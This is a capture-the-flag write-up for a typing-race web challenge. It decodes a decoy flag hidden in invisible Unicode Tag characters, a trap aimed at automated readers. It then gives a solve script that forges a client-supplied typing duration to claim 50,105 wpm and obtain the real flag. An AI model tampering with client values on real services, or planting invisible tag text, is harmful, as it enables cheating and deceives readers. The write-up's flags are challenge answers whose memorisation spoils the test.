# mechanical keyboard — warmup (id 71)

> my keyboard has a gaming mode so this should be easy

**Author:** bl0rph
**Service:** https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club

The site is a small typing game: you load a passage via `/api/race`, type the text, and the client sends the result to `/api/result`. The leaderboard shows a record of **50,000 wpm**; you have to beat it to get the flag.

## The fake flag hidden in Unicode Tags

Opening the page, you quickly run into a trap: a long invisible text made of Unicode *Tags* characters (U+E0000–U+E007F) is hidden in the HTML, for instance after "leaderboard". You can decode it by subtracting the `0xE0000` offset from each character:

```bash
python3 - <<'PY'
data = open("kb.html", encoding="utf-8").read()
print("".join(chr(ord(c)-0xE0000) for c in data
              if 0xE0000 <= ord(c) <= 0xE007F and 0x20 <= ord(c)-0xE0000 <= 0x7e))
PY
# shellmates{mk_l34d3rb04rd_r34d_wh0l3s4l3}
```

That is **not** the real flag: it's a decoy for automated readers (the same kind of decoy exists on other pages of the event). The real game lives in the application, and the real flag is returned by the server once the record is beaten.

## A stopwatch supplied by the client

The `static/game.js` JavaScript reveals how it works:

- `GET /api/race` returns a passage and a signed `race` token;
- once the text is fully typed, the client does:

```js
fetch("/api/result", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ race, text: typed, duration_ms: durationMs }),
});
```

The server recomputes the WPM from `text` and `duration_ms`. The client-side comment even says: "Once finished, round the time the same way the submission does". In other words, **the duration comes from the client**, and the server never checks that it matches a real typing time.

For a 238-character passage (with spaces counted differently: 47.6 "words" of 5 characters), with `duration_ms = 57`:

```text
wpm = (238 / 5) / (57 / 60000) ≈ 50 105 wpm
```

That is just above the 50,000 wpm record, with enough margin that rounding isn't a concern.

## Beating the record in one request

The script therefore fetches a race via `/api/race`, posts the exact text along with `duration_ms: 57` to `/api/result`, and reads the flag from the response. Run it with:

```bash
python3 challenges/warmup/mechanical-keyboard/solve.py
```

Server response:

```json
{
  "beat": true,
  "flag": "shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}",
  "message": "New record. thock_prophet has been informed.",
  "record": 50000,
  "wpm": 50105
}
```

The `beat` field flips to `true`, `wpm` is indeed `50105`, and the server returns the flag in the same JSON. The script also accepts a base URL as its first argument (`sys.argv[1]`) if you need to target another instance.

## The solve script

```python
#!/usr/bin/env python3
"""mechanical keyboard (id 71) — solveur.

Le client envoie au serveur le texte exact et une duree en millisecondes ;
le serveur calcule les WPM et renvoie le flag si le record de 50 000 WPM est
battu. On recupere une course (texte + jeton signe), puis on poste le texte
complet avec duration_ms=57 (~50 105 WPM pour 238 caracteres).
"""
import requests, urllib3, sys
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
race = s.get(BASE + "/api/race").json()
payload = {"race": race["race"], "text": race["text"], "duration_ms": 57}
r = s.post(BASE + "/api/result", json=payload)
print(r.status_code, r.text)
if r.ok and r.json().get("flag"):
    print("[+] FLAG:", r.json()["flag"])
```

## The flag

```text
shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}
```
